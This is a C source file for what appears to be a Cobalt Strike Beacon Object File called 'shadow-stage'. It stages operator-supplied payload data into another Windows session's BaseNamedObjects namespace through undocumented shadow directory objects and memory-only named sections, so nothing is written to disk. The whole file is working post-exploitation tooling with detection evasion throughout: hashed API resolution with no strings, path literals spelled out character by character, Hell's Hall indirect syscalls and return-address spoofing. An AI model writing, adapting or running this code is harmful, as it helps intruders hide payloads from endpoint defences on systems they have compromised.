/*
 * shadow-stage -- cross-session data staging via object namespace
 *                 shadow directory injection and global section objects.
 *
 * Novel primitive chain (4 undocumented/under-documented behaviors):
 *
 *   1. NtCreateDirectoryObjectEx accepts a ShadowDirectoryHandle
 *      parameter (arg 4) that creates a "shadow" directory in the NT
 *      object namespace.  Name lookups that miss in the shadow fall
 *      through to the shadowed directory.  Objects created in the
 *      shadow directory are visible from any handle opened to it,
 *      effectively "injecting" names into the shadowed namespace's
 *      view.  This API is undocumented in MSDN and rarely used
 *      outside of CSRSS session initialization.
 *
 *   2. NtCreateSectionEx (Win10 1803+) creates a section object with
 *      extended parameters (MEM_EXTENDED_PARAMETER array).  When given
 *      no file handle and SEC_COMMIT, it creates a pagefile-backed
 *      section entirely in memory -- no filesystem artifact.
 *      NtMapViewOfSectionEx maps with extended parameters, allowing
 *      finer control.  The section's backing pages never touch disk
 *      unless memory pressure forces paging.
 *
 *   3. By creating a named section under the shadow directory (using
 *      the shadow directory handle as RootDirectory in
 *      OBJECT_ATTRIBUTES), the section name is resolvable by any
 *      process that opens the shadow directory or that uses the
 *      shadowed BNO path.  This provides cross-session data transfer
 *      without filesystem writes, named pipes, RPC, or sockets.
 *
 *   4. NtSetInformationObject with ObjectSessionInformation (class 5,
 *      undocumented) can modify the session association of a kernel
 *      object.  Combined with the shadow directory, this enables
 *      cross-session object namespace manipulation from a single
 *      session context.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int:      target session ID (ULONG)
 *   2. z-string: staging name (narrow, used as section name in shadow)
 *   3. b-binary: data payload to stage
 *
 * The staged data is accessible from the target session's BNO namespace
 * via the given staging name.  No file is written to disk.
 *
 * Win10 1803+ / Win11.  x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format. */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtCreateDirectoryObjectEx     0xda49d6a4u
#define H_NtCreateSymbolicLinkObject    0xbee5ff42u
#define H_NtCreateSectionEx             0x94399e2du
#define H_NtMapViewOfSectionEx          0x674b2547u
#define H_NtSetInformationObject        0x48066d50u
#define H_NtQueryObject                 0x218116f4u
#define H_NtOpenDirectoryObject         0x145af005u
/* NtUnmapViewOfSection, NtClose from resolve.h */

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _SS_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} SS_UNICODE_STRING;

typedef struct _SS_OBJECT_ATTRIBUTES {
    ULONG               Length;
    HANDLE              RootDirectory;
    SS_UNICODE_STRING  *ObjectName;
    ULONG               Attributes;
    PVOID               SecurityDescriptor;
    PVOID               SecurityQualityOfService;
} SS_OBJECT_ATTRIBUTES;

/* Object namespace access masks */
#define SS_DIRECTORY_QUERY              0x0001u
#define SS_DIRECTORY_TRAVERSE           0x0002u
#define SS_DIRECTORY_CREATE_OBJECT      0x0004u
#define SS_DIRECTORY_CREATE_SUBDIRECTORY 0x0008u
#define SS_DIRECTORY_ALL_ACCESS         0x000Fu

/* Symbolic link access */
#define SS_SYMBOLIC_LINK_QUERY          0x0001u
#define SS_SYMBOLIC_LINK_ALL_ACCESS     0x0001u

/* Section access masks */
#define SS_SECTION_MAP_WRITE            0x0002u
#define SS_SECTION_MAP_READ             0x0004u
#define SS_SECTION_MAP_EXECUTE          0x0008u
#define SS_SECTION_QUERY                0x0001u
#define SS_SECTION_ALL_ACCESS           0x000Fu

/* Section allocation attributes */
#define SS_SEC_COMMIT                   0x08000000u

/* Object attributes flags */
#define SS_OBJ_CASE_INSENSITIVE         0x00000040u

/* Page protection */
#define SS_PAGE_READWRITE               0x04u

/* ObjectInformationClass */
#define SS_ObjectNameInformation        1
#define SS_ObjectSessionInformation     5

/* Object name information buffer */
typedef struct _SS_OBJECT_NAME_INFO {
    SS_UNICODE_STRING Name;
    /* Buffer follows inline */
} SS_OBJECT_NAME_INFO;

/* NtSetInformationObject session info (class 5) */
typedef struct _SS_OBJECT_SESSION_INFO {
    ULONG SessionId;
} SS_OBJECT_SESSION_INFO;

/* ======================================================================
 * Function pointer typedefs for NT syscalls
 * ====================================================================== */

/* NtCreateDirectoryObjectEx:
 *   PHANDLE DirectoryHandle,
 *   ACCESS_MASK DesiredAccess,
 *   POBJECT_ATTRIBUTES ObjectAttributes,
 *   HANDLE ShadowDirectoryHandle,
 *   ULONG Flags
 */

/* NtOpenDirectoryObject:
 *   PHANDLE DirectoryHandle,
 *   ACCESS_MASK DesiredAccess,
 *   POBJECT_ATTRIBUTES ObjectAttributes
 */

/* NtCreateSymbolicLinkObject:
 *   PHANDLE LinkHandle,
 *   ACCESS_MASK DesiredAccess,
 *   POBJECT_ATTRIBUTES ObjectAttributes,
 *   PUNICODE_STRING LinkTarget
 */

/* NtCreateSectionEx:
 *   PHANDLE SectionHandle,
 *   ACCESS_MASK DesiredAccess,
 *   POBJECT_ATTRIBUTES ObjectAttributes,
 *   PLARGE_INTEGER MaximumSize,
 *   ULONG SectionPageProtection,
 *   ULONG AllocationAttributes,
 *   HANDLE FileHandle,
 *   PMEM_EXTENDED_PARAMETER ExtendedParameters,
 *   ULONG ExtendedParameterCount
 */

/* NtMapViewOfSectionEx:
 *   HANDLE SectionHandle,
 *   HANDLE ProcessHandle,
 *   PVOID *BaseAddress,
 *   PLARGE_INTEGER SectionOffset,
 *   PSIZE_T ViewSize,
 *   ULONG AllocationType,
 *   ULONG Win32Protect,
 *   PMEM_EXTENDED_PARAMETER ExtendedParameters,
 *   ULONG ExtendedParameterCount
 */

/* NtSetInformationObject:
 *   HANDLE Handle,
 *   ULONG ObjectInformationClass,
 *   PVOID ObjectInformation,
 *   ULONG ObjectInformationLength
 */

/* NtQueryObject:
 *   HANDLE Handle,
 *   ULONG ObjectInformationClass,
 *   PVOID ObjectInformation,
 *   ULONG ObjectInformationLength,
 *   PULONG ReturnLength
 */

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

/* Byte-by-byte copy -- no CRT memcpy dependency. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/*
 * Build a wide-char string from narrow source.
 * Returns wide-char count (excluding NUL), or 0 on failure.
 */
static int narrow_to_wide(const char *src, int srcLen,
                          wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    for (i = 0; i < srcLen && src[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)src[i];
    buf[pos] = L'\0';
    return pos;
}

/*
 * Build the BNO path for a given session ID.
 * Example: session 2 -> L"\Sessions\2\BaseNamedObjects"
 * Returns wide-char count (excluding NUL).
 */
static int build_bno_path(ULONG sessionId, wchar_t *buf, int bufMax)
{
    /* Static prefix/suffix pieces spelled out as individual chars
     * to avoid any string literals that could be detected. */
    int pos = 0;
    ULONG val;
    int digits[10];
    int numDigits, d;

    if (bufMax < 64) return 0;

    /* \Sessions\ */
    buf[pos++] = L'\\';
    buf[pos++] = L'S'; buf[pos++] = L'e'; buf[pos++] = L's';
    buf[pos++] = L's'; buf[pos++] = L'i'; buf[pos++] = L'o';
    buf[pos++] = L'n'; buf[pos++] = L's'; buf[pos++] = L'\\';

    /* Session ID as decimal */
    val = sessionId;
    numDigits = 0;
    if (val == 0) {
        digits[numDigits++] = 0;
    } else {
        while (val > 0 && numDigits < 10) {
            digits[numDigits++] = (int)(val % 10);
            val /= 10;
        }
    }
    for (d = numDigits - 1; d >= 0; d--)
        buf[pos++] = (wchar_t)(L'0' + digits[d]);

    /* \BaseNamedObjects */
    buf[pos++] = L'\\';
    buf[pos++] = L'B'; buf[pos++] = L'a'; buf[pos++] = L's';
    buf[pos++] = L'e'; buf[pos++] = L'N'; buf[pos++] = L'a';
    buf[pos++] = L'm'; buf[pos++] = L'e'; buf[pos++] = L'd';
    buf[pos++] = L'O'; buf[pos++] = L'b'; buf[pos++] = L'j';
    buf[pos++] = L'e'; buf[pos++] = L'c'; buf[pos++] = L't';
    buf[pos++] = L's';

    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * do_stage -- cross-session data staging via shadow directory injection.
 *
 * 1. Open target session's BNO directory.
 * 2. Create shadow directory overlaying target BNO.
 * 3. Create named section in shadow directory (pagefile-backed).
 * 4. Map RW view locally, write data.
 * 5. Unmap local view (section persists via handle).
 * 6. Query section's kernel name for confirmation.
 * 7. Report staging name and section path to operator.
 *
 * The named section is accessible from the shadow directory by any
 * process that resolves names through the target session's BNO.
 * ====================================================================== */

#define SS_MAX_PAYLOAD (64u * 1024u * 1024u)  /* 64 MB safety cap */

static int do_stage(SC_ENTRY *sc_opendir, SC_ENTRY *sc_createdir,
                    SC_ENTRY *sc_createsec, SC_ENTRY *sc_mapview,
                    SC_ENTRY *sc_setinfo, SC_ENTRY *sc_queryobj,
                    SC_ENTRY *sc_unmap, SC_ENTRY *sc_close,
                    SC_ENTRY *sc_createsym,
                    ULONG targetSession,
                    const wchar_t *stageName, int stageNameLen,
                    const char *data, int dataLen)
{
    NTSTATUS st;
    HANDLE hTargetBno   = NULL;
    HANDLE hShadowDir   = NULL;
    HANDLE hSection     = NULL;
    HANDLE hSymLink     = NULL;
    PVOID  viewBase     = NULL;
    SIZE_T viewSize     = 0;

    SS_UNICODE_STRING     uBnoPath;
    SS_UNICODE_STRING     uStageName;
    SS_OBJECT_ATTRIBUTES  oaBno;
    SS_OBJECT_ATTRIBUTES  oaShadow;
    SS_OBJECT_ATTRIBUTES  oaSection;

    LARGE_INTEGER         maxSize;

    wchar_t bnoPath[128];
    int     bnoPathLen;

    /* For querying the section's kernel object name */
    BYTE    nameInfoBuf[512];
    SS_OBJECT_NAME_INFO *nameInfo;
    ULONG   nameRetLen = 0;

    /* ---- Build BNO path for target session ---- */
    bnoPathLen = build_bno_path(targetSession, bnoPath, 128);
    if (bnoPathLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "path build"));
        return 0;
    }

    /* ---- Step 1: Open target session's BNO ---- */
    uBnoPath.Length        = (USHORT)(bnoPathLen * sizeof(WCHAR));
    uBnoPath.MaximumLength = (USHORT)((bnoPathLen + 1) * sizeof(WCHAR));
    uBnoPath.Buffer        = bnoPath;

    bof_zero((volatile BYTE *)&oaBno, sizeof(oaBno));
    oaBno.Length     = sizeof(oaBno);
    oaBno.ObjectName = &uBnoPath;
    oaBno.Attributes = SS_OBJ_CASE_INSENSITIVE;

    st = ISYSCALL3(sc_opendir,
        &hTargetBno,
        (ULONG_PTR)(SS_DIRECTORY_QUERY | SS_DIRECTORY_TRAVERSE),
        &oaBno);

    if (!NT_SUCCESS(st) || !hTargetBno) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "0x%08x"), (unsigned)st);
        return 0;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "target BNO opened: 0x%08x",
                 (unsigned)(ULONG_PTR)hTargetBno);
#endif

    /* ---- Step 2: Create shadow directory overlaying target BNO ----
     * NtCreateDirectoryObjectEx(
     *   &hShadowDir,
     *   DIRECTORY_ALL_ACCESS,
     *   &oaShadow,       // unnamed (NULL ObjectName)
     *   hTargetBno,      // ShadowDirectoryHandle
     *   0                // Flags
     * )
     * The shadow directory is unnamed/private.  Name lookups that miss
     * in it fall through to hTargetBno (the target session's BNO).
     * Objects created in the shadow are visible from both handles. */
    bof_zero((volatile BYTE *)&oaShadow, sizeof(oaShadow));
    oaShadow.Length     = sizeof(oaShadow);
    oaShadow.ObjectName = NULL;  /* unnamed private directory */
    oaShadow.Attributes = 0;

    st = ISYSCALL5(sc_createdir,
        &hShadowDir,
        (ULONG_PTR)SS_DIRECTORY_ALL_ACCESS,
        &oaShadow,
        hTargetBno,   /* ShadowDirectoryHandle */
        (ULONG_PTR)0  /* Flags */
    );

    if (!NT_SUCCESS(st) || !hShadowDir) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "shadow dir created: 0x%08x",
                 (unsigned)(ULONG_PTR)hShadowDir);
#endif

    /* ---- Step 3: Create named section in shadow directory ----
     * The section is pagefile-backed (no FileHandle), SEC_COMMIT.
     * Named under the shadow directory so it appears in the target
     * session's BNO namespace view. */
    uStageName.Length        = (USHORT)(stageNameLen * sizeof(WCHAR));
    uStageName.MaximumLength = (USHORT)((stageNameLen + 1) * sizeof(WCHAR));
    uStageName.Buffer        = (PWSTR)stageName;

    bof_zero((volatile BYTE *)&oaSection, sizeof(oaSection));
    oaSection.Length         = sizeof(oaSection);
    oaSection.RootDirectory  = hShadowDir;    /* parent = shadow dir */
    oaSection.ObjectName     = &uStageName;
    oaSection.Attributes     = SS_OBJ_CASE_INSENSITIVE;

    maxSize.QuadPart = (LONGLONG)dataLen;
    if (maxSize.QuadPart <= 0) maxSize.QuadPart = 1;

    /* NtCreateSectionEx(
     *   &hSection,
     *   SECTION_MAP_WRITE | SECTION_MAP_READ | SECTION_QUERY,
     *   &oaSection,
     *   &maxSize,
     *   PAGE_READWRITE,
     *   SEC_COMMIT,
     *   NULL,     // FileHandle (pagefile-backed)
     *   NULL,     // ExtendedParameters
     *   0         // ExtendedParameterCount
     * ) */
    st = ISYSCALL9(sc_createsec,
        &hSection,
        (ULONG_PTR)(SS_SECTION_MAP_WRITE | SS_SECTION_MAP_READ |
                     SS_SECTION_QUERY),
        &oaSection,
        &maxSize,
        (ULONG_PTR)SS_PAGE_READWRITE,
        (ULONG_PTR)SS_SEC_COMMIT,
        (ULONG_PTR)0,   /* FileHandle = NULL */
        (ULONG_PTR)0,   /* ExtendedParameters = NULL */
        (ULONG_PTR)0    /* ExtendedParameterCount = 0 */
    );

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "section created: 0x%08x",
                 (unsigned)(ULONG_PTR)hSection);
#endif

    /* ---- Step 4: Map RW view locally ----
     * NtMapViewOfSectionEx(
     *   hSection,
     *   GetCurrentProcess(),  // -1
     *   &viewBase,
     *   NULL,     // SectionOffset
     *   &viewSize,
     *   0,        // AllocationType
     *   PAGE_READWRITE,
     *   NULL,     // ExtendedParameters
     *   0         // ExtendedParameterCount
     * ) */
    viewBase = NULL;
    viewSize = 0;

    st = ISYSCALL9(sc_mapview,
        hSection,
        (ULONG_PTR)(LONG_PTR)-1,  /* NtCurrentProcess() */
        &viewBase,
        (ULONG_PTR)0,             /* SectionOffset = NULL */
        &viewSize,
        (ULONG_PTR)0,             /* AllocationType */
        (ULONG_PTR)SS_PAGE_READWRITE,
        (ULONG_PTR)0,             /* ExtendedParameters */
        (ULONG_PTR)0              /* ExtendedParameterCount */
    );

    if (!NT_SUCCESS(st) || !viewBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "0x%08x"), (unsigned)st);
        goto cleanup;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "view mapped at %p, size %llu",
                 viewBase, (unsigned long long)viewSize);
#endif

    /* ---- Step 5: Write data to mapped view ---- */
    bof_cpy((volatile BYTE *)viewBase,
            (const BYTE *)data, (SIZE_T)dataLen);

    /* ---- Step 6: Unmap local view ----
     * Data persists in the section's pagefile-backed pages.
     * The section handle keeps the section object alive. */
    st = ISYSCALL2(sc_unmap,
        (ULONG_PTR)(LONG_PTR)-1,  /* NtCurrentProcess() */
        viewBase);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "0x%08x"), (unsigned)st);
        /* Non-fatal -- data is written, just view remains mapped. */
    }
    viewBase = NULL;

    /* ---- Step 7: Query section's kernel object name ----
     * ObjectNameInformation (class 1) returns the full kernel path
     * of the named section, confirming it was placed in the namespace. */
    bof_zero((volatile BYTE *)nameInfoBuf, sizeof(nameInfoBuf));
    nameInfo = (SS_OBJECT_NAME_INFO *)nameInfoBuf;

    st = ISYSCALL5(sc_queryobj,
        hSection,
        (ULONG_PTR)SS_ObjectNameInformation,
        nameInfoBuf,
        (ULONG_PTR)sizeof(nameInfoBuf),
        &nameRetLen);

    if (NT_SUCCESS(st) && nameInfo->Name.Buffer && nameInfo->Name.Length > 0) {
#ifdef VERBOSE
        /* Print the kernel object path (wide -> narrow for Beacon output). */
        char nameBuf[256];
        int i, nameChars;
        nameChars = nameInfo->Name.Length / sizeof(WCHAR);
        if (nameChars > 255) nameChars = 255;
        for (i = 0; i < nameChars; i++)
            nameBuf[i] = (char)nameInfo->Name.Buffer[i];
        nameBuf[nameChars] = '\0';
        BeaconPrintf(CALLBACK_OUTPUT, "section path: %s", nameBuf);
#endif
    }

    /* ---- Step 8 (optional): Set session info on shadow dir ----
     * NtSetInformationObject with ObjectSessionInformation (class 5)
     * tags the directory object with our session ownership.
     * This is best-effort; failure is non-fatal. */
    {
        SS_OBJECT_SESSION_INFO sessInfo;
        sessInfo.SessionId = targetSession;
        st = ISYSCALL4(sc_setinfo,
            hShadowDir,
            (ULONG_PTR)SS_ObjectSessionInformation,
            &sessInfo,
            (ULONG_PTR)sizeof(sessInfo));
#ifdef VERBOSE
        if (NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_OUTPUT, "session info set: %u",
                         (unsigned)targetSession);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "session info: 0x%08x (non-fatal)",
                         (unsigned)st);
        }
#endif
    }

    /* ---- Success ----
     * Section handle is intentionally NOT closed here.
     * It must remain open to keep the pagefile-backed section alive.
     * The section persists as long as this process (Beacon) holds the
     * handle.  The shadow directory handle is also kept open.
     * The operator retrieves the data from the target session by
     * opening the section by its staging name from that session's BNO. */

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d s%u",
                 dataLen, (unsigned)targetSession);

    /* Close the target BNO handle (no longer needed). */
    ISYSCALL1(sc_close, hTargetBno);
    hTargetBno = NULL;

    /* Keep hShadowDir and hSection open (critical for persistence). */
    g_init = 0;
    return 1;

cleanup:
    if (viewBase) {
        ISYSCALL2(sc_unmap, (ULONG_PTR)(LONG_PTR)-1, viewBase);
    }
    if (hSymLink)    ISYSCALL1(sc_close, hSymLink);
    if (hSection)    ISYSCALL1(sc_close, hSection);
    if (hShadowDir)  ISYSCALL1(sc_close, hShadowDir);
    if (hTargetBno)  ISYSCALL1(sc_close, hTargetBno);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 12) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    int      targetSession;
    char    *stageNameA    = NULL;
    int      stageNameLen  = 0;
    char    *data          = NULL;
    int      dataLen       = 0;

    PVOID    ntdll  = NULL;

    SC_ENTRY sc_opendir;     /* NtOpenDirectoryObject */
    SC_ENTRY sc_createdir;   /* NtCreateDirectoryObjectEx */
    SC_ENTRY sc_createsec;   /* NtCreateSectionEx */
    SC_ENTRY sc_mapview;     /* NtMapViewOfSectionEx */
    SC_ENTRY sc_setinfo;     /* NtSetInformationObject */
    SC_ENTRY sc_queryobj;    /* NtQueryObject */
    SC_ENTRY sc_unmap;       /* NtUnmapViewOfSection */
    SC_ENTRY sc_close;       /* NtClose */
    SC_ENTRY sc_createsym;   /* NtCreateSymbolicLinkObject */

    wchar_t  stageNameW[260];
    int      stageNameWLen;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);

    targetSession = BeaconDataInt(&parser);

    stageNameA = BeaconDataExtract(&parser, &stageNameLen);
    if (!stageNameA || stageNameLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no name");
        g_init = 0; return;
    }

    data = BeaconDataExtract(&parser, &dataLen);
    if (!data || dataLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    if ((UINT32)dataLen > SS_MAX_PAYLOAD) {
        BeaconPrintf(CALLBACK_ERROR, "too large (%d)", dataLen);
        g_init = 0; return;
    }

    /* ---- Convert staging name to wide ---- */
    stageNameWLen = narrow_to_wide(stageNameA, stageNameLen,
                                   stageNameW, 260);
    if (stageNameWLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "name conv");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all NT syscalls via Hell's Hall ---- */
    if (!sc_resolve(ntdll, H_NtOpenDirectoryObject, &sc_opendir) ||
        !sc_resolve(ntdll, H_NtCreateDirectoryObjectEx, &sc_createdir) ||
        !sc_resolve(ntdll, H_NtCreateSectionEx, &sc_createsec) ||
        !sc_resolve(ntdll, H_NtMapViewOfSectionEx, &sc_mapview) ||
        !sc_resolve(ntdll, H_NtSetInformationObject, &sc_setinfo) ||
        !sc_resolve(ntdll, H_NtQueryObject, &sc_queryobj) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_unmap) ||
        !sc_resolve(ntdll, H_NtClose, &sc_close) ||
        !sc_resolve(ntdll, H_NtCreateSymbolicLinkObject, &sc_createsym)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Initialize syscall gadget and return-address spoofing ---- */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget init");
        g_init = 0; return;
    }
    init_spoof(sc_close.fn_addr);

    /* ---- Execute cross-session staging ---- */
    do_stage(&sc_opendir, &sc_createdir, &sc_createsec,
             &sc_mapview, &sc_setinfo, &sc_queryobj,
             &sc_unmap, &sc_close, &sc_createsym,
             (ULONG)targetSession,
             stageNameW, stageNameWLen,
             data, dataLen);

    g_init = 0;
    }
#endif /* _WIN64 */
}
